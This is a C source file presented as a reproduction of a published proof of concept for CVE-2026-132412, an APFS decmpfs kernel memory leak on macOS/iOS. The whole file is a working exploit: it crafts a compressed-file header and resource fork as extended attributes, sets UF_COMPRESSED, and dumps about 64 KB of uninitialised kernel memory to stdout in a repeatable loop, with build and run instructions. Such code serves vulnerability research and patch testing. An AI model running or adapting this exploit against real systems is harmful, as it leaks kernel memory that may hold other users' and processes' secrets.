// CVE-2026-132412 — "Missed a Spot" PoC (willenborg.dev/blog/missed-a-spot)
//
// Verbatim reproduction of the published PoC. The only changes are:
//   * LOOPS is taken from argv[2] (default 1) so repeated decode can be measured;
//   * MODE=full|single in the environment selects the control vectors.
//
// build: cc -O2 -o poc poc.c
// run:   ./poc /path/on/apfs f [loops]
//
// Expected on a patched system (iOS/macOS 27.2+): read() returns 0 bytes and
// the program prints the "patched" line. On a vulnerable system the read-back
// hands back 65520 bytes of recycled kernel memory from [16, 65536).
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/xattr.h>
#include <unistd.h>

#define CHUNK 65536
#define SIZE  (2 * CHUNK)   // hdr->uncompressed_size

int main(int argc, char **argv) {
    int loops = (argc > 2) ? atoi(argv[2]) : 1;
    if (loops < 1) loops = 1;
    const char *mode = getenv("MODE");
    if (!mode) mode = "leak";

    // header: magic "cmpf" LE, type 10 (Stored), uncompressed_size 131072
    char hdr[16] = { 'f','p','m','c', 10,0,0,0, 0,0,2,0,0,0,0,0 };
    if (strcmp(mode, "single") == 0) {
        // control: one short chunk, uncompressed_size = 64k (bytes 10..11 are
        // the high half of the LE u32: 0x00010000 -> 00 00 01 00)
        hdr[10] = 1; hdr[11] = 0;
    }

    // resource fork: table_size, one end_offset per chunk, then the chunks
    static unsigned char rsrc[12 + 2 * (1 + CHUNK)];
    size_t rsrcLen;
    uint32_t table[3];
    if (strcmp(mode, "single") == 0) {
        table[0] = 8; table[1] = 8 + 17;
        rsrcLen = 8 + 17;
        memcpy(rsrc, table, 8);
        rsrc[8] = 0xCC; memset(rsrc + 9, 0xAA, 16);
    } else if (strcmp(mode, "full") == 0) {
        // control: both chunks full -> did_read == rounded_uplSize
        table[0] = 12; table[1] = 12 + 1 + CHUNK; table[2] = 12 + 1 + CHUNK + 1 + CHUNK;
        rsrcLen = 12 + 1 + CHUNK + 1 + CHUNK;
        memcpy(rsrc, table, sizeof table);
        rsrc[12] = 0xCC; memset(rsrc + 13, 0xAA, CHUNK);
        rsrc[13 + CHUNK] = 0xCC; memset(rsrc + 14 + CHUNK, 0xBB, CHUNK);
    } else {
        table[0] = 12; table[1] = 12 + 17; table[2] = 12 + 17 + 1 + CHUNK;
        rsrcLen = 12 + 17 + 1 + CHUNK;
        memcpy(rsrc, table, sizeof table);
        rsrc[12] = 0xCC; memset(rsrc + 13, 0xAA, 16);
        rsrc[29] = 0xCC; memset(rsrc + 30, 0xBB, CHUNK);
    }

    close(open(argv[1], O_CREAT | O_TRUNC | O_RDWR, 0644));
    setxattr(argv[1], "com.apple.decmpfs", hdr, 16, 0, XATTR_NOFOLLOW);
    setxattr(argv[1], "com.apple.ResourceFork", rsrc, rsrcLen, 0, XATTR_NOFOLLOW);
    chflags(argv[1], 0x20); // set UF_COMPRESSED

    static unsigned char out[SIZE];
    ssize_t n = read(open(argv[1], O_RDONLY), out, SIZE);
    if (n <= 0) {
        fprintf(stderr, "This system is patched. read() returned %zd (errno=%d).\n", n, errno);
        return 1;
    }

    unsigned char *m = mmap(0, SIZE, PROT_READ, MAP_SHARED,
                            open(argv[1], O_RDONLY), 0);
    if (m == MAP_FAILED) { perror("mmap"); return 1; }

    for (int i = 0; i < loops; i++) {
        // Both chunks must be faulted at once.
        madvise(m, SIZE, MADV_WILLNEED);
        // chunk 0 wrote 16 bytes, so [16, 65536) was never written or zeroed
        fwrite(m + 16, 1, CHUNK - 16, stdout);
        msync(m, SIZE, MS_INVALIDATE); // evict; the next loop decodes again
    }
    return 0;
}
